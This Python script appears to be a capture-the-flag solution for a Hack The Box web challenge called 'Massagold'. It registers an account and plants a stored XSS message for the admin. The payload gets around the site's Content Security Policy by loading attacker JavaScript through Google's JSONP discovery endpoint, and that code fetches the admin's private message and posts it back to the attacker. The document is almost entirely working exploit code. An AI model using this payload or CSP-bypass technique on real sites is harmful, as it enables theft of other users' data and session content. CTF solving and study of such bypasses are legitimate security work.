#!/usr/bin/env python3
"""Massagold full exploit: stored XSS + Google JSONP CSP bypass."""

import argparse
import html
import random
import re
import string
import time
import urllib.parse

import requests


FLAG_RE = re.compile(r"HTB\{[^}]+\}")


def randstr(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


def register_and_login(base: str):
    s = requests.Session()
    username = f"u{randstr(8)}"
    password = randstr(16)

    r = s.post(f"{base}/register", data={"username": username, "password": password}, allow_redirects=False)
    if r.status_code not in (302, 303):
        raise SystemExit(f"[-] register failed: HTTP {r.status_code}")

    r = s.post(f"{base}/login", data={"username": username, "password": password}, allow_redirects=False)
    if r.status_code not in (302, 303):
        raise SystemExit(f"[-] login failed: HTTP {r.status_code}")

    return s, username, password


def inbox_message_ids(s: requests.Session, base: str):
    r = s.get(f"{base}/", timeout=10)
    r.raise_for_status()
    # de-duplicate while preserving order
    seen, ids = set(), []
    for mid in re.findall(r'/messages/(\d+)', r.text):
        if mid not in seen:
            seen.add(mid)
            ids.append(mid)
    return ids


def read_message(s: requests.Session, base: str, mid: str):
    r = s.get(f"{base}/messages/{mid}", timeout=10)
    r.raise_for_status()
    m = re.search(r'<pre class="letter-copy">(.*?)</pre>', r.text, re.S)
    body = html.unescape(m.group(1).strip()) if m else r.text
    return body, r.text


def send_admin_exfil_payload(s: requests.Session, base: str, username: str):
    # Google's JSONP endpoint reflects invalid callback names as executable
    # JavaScript before returning an error object.  Make the reflected callback
    # evaluate to a no-op function so the API's trailing ({error...}) call is
    # syntactically valid after our fetch/exfil code runs.
    js = (
        "(function(){"
        "fetch('/messages/1').then(function(r){return r.text()})"
        ".then(function(t){return fetch('/messages',{method:'POST',"
        "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
        f"body:'to_username={username}&content='+encodeURIComponent(t)"
        "})});"
        "return function(){}"
        "})()"
    )
    src = "https://www.googleapis.com/discovery/v1/apis?callback=" + urllib.parse.quote(js, safe="")
    payload = f'</pre><script src="{html.escape(src, quote=True)}"></script><pre>'

    r = s.post(f"{base}/messages", data={"to_username": "admin", "content": payload}, allow_redirects=False)
    if r.status_code not in (302, 303):
        raise SystemExit(f"[-] failed to send payload to admin: HTTP {r.status_code}")
    return payload


def solve(base: str, wait: int):
    base = base.rstrip("/")
    print(f"[*] target: {base}")

    s, username, password = register_and_login(base)
    print(f"[+] registered/logged in as {username}:{password}")

    payload = send_admin_exfil_payload(s, base, username)
    print("[+] sent stored XSS / Google JSONP arbitrary-JS payload to admin")
    print("[*] concrete payload:")
    print(payload)
    print(f"[*] waiting {wait}s for bot...")
    time.sleep(wait)

    ids = inbox_message_ids(s, base)
    print(f"[*] inbox message ids: {ids}")
    for mid in ids:
        body, raw = read_message(s, base, mid)
        flag = FLAG_RE.search(body) or FLAG_RE.search(raw)
        if flag:
            print(f"[+] FLAG: {flag.group(0)}")
            return flag.group(0)
    print("[-] no flag found; bot may be slow/offline")
    return None


def main():
    ap = argparse.ArgumentParser(description="Massagold JSONP/XSS primitive verifier")
    ap.add_argument("--target", "-t", required=True, help="base URL, e.g. http://127.0.0.1:8081")
    ap.add_argument("--wait", type=int, default=15, help="seconds to wait for admin bot")
    args = ap.parse_args()
    solve(args.target, args.wait)


if __name__ == "__main__":
    main()
